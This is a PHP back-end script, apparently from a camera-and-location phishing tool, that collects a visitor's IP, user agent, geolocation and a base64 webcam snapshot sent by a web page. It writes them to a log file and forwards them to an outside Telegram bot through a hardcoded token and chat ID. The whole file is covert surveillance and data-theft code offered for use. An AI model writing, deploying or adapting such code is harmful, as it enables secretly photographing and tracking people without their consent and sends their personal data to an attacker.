<?php
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);

function getClientIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) return $_SERVER['HTTP_X_FORWARDED_FOR'];
    else return $_SERVER['REMOTE_ADDR'];
}

$ip = getClientIP();
$logFile = fopen("log.html", 'a');
fwrite($logFile, "<b>[DEBUG] Request Received at:</b> " . date("Y-m-d H:i:s") . "<br>");

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $date = htmlspecialchars($_POST['date'] ?? 'Missing');
    $uagent = htmlspecialchars($_POST['uagent'] ?? 'Missing');
    $time = htmlspecialchars($_POST['times'] ?? 'Missing');
    $loca = htmlspecialchars($_POST['loca'] ?? 'Missing');
    $pics = $_POST['pics'] ?? "";

    fwrite($logFile, "✅ POST data captured<br>");
    $data = "📌 <b>Date:</b> $date<br><b>Time:</b> $time<br><b>IP:</b> $ip<br><b>User Agent:</b> $uagent<br><b>Location:</b> $loca<br>";
    fwrite($logFile, $data);

    if (!empty($pics)) {
        $pics = str_replace(" ", "+", htmlspecialchars($pics));
        $imgTag = "<img src='$pics' width='320' height='240' alt='Camera Capture'><br>";
        fwrite($logFile, $imgTag);
    }

    fwrite($logFile, "<hr><br>");
    fclose($logFile);

    $message = "📡 <b>New Visitor Log</b>
"
             . "🗓️ <b>Date:</b> $date
"
             . "⏰ <b>Time:</b> $time
"
             . "🌐 <b>IP:</b> $ip
"
             . "📱 <b>User Agent:</b> $uagent
"
             . "📍 <b>Location:</b> $loca";

    sendToTelegram($message, $pics);
} else {
    fwrite($logFile, "❌ Not a POST request.<br><hr><br>");
    fclose($logFile);
}

function sendToTelegram($textMsg, $imageBase64 = "") {
    $botToken = "8208488362:AAGLQV8aAzeEaVc5FrKoalcFM_R3Y2bgCs0";
    $chatId = "7227756726";

    $urlMsg = "https://api.telegram.org/bot$botToken/sendMessage";
    $response = @file_get_contents($urlMsg . "?" . http_build_query([
        'chat_id' => $chatId,
        'text' => $textMsg,
        'parse_mode' => 'HTML'
    ]));

    if ($response === FALSE) {
        file_put_contents("log.html", "[Telegram Text ERROR] Could not send message<br>", FILE_APPEND);
    }

    if (!empty($imageBase64)) {
        $imgData = base64_decode(preg_replace('#^data:image/\w+;base64,#i', '', $imageBase64));
        $tmpFile = tempnam(sys_get_temp_dir(), 'photo');
        file_put_contents($tmpFile, $imgData);

        $ch = curl_init("https://api.telegram.org/bot$botToken/sendPhoto");
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POSTFIELDS => [
                'chat_id' => $chatId,
                'photo' => new CURLFile($tmpFile, 'image/png', 'snapshot.png')
            ]
        ]);
        $imgResponse = curl_exec($ch);

        if ($imgResponse === false) {
            file_put_contents("log.html", "[Telegram Image ERROR] " . curl_error($ch) . "<br>", FILE_APPEND);
        }

        curl_close($ch);
        unlink($tmpFile);
    }
}
?>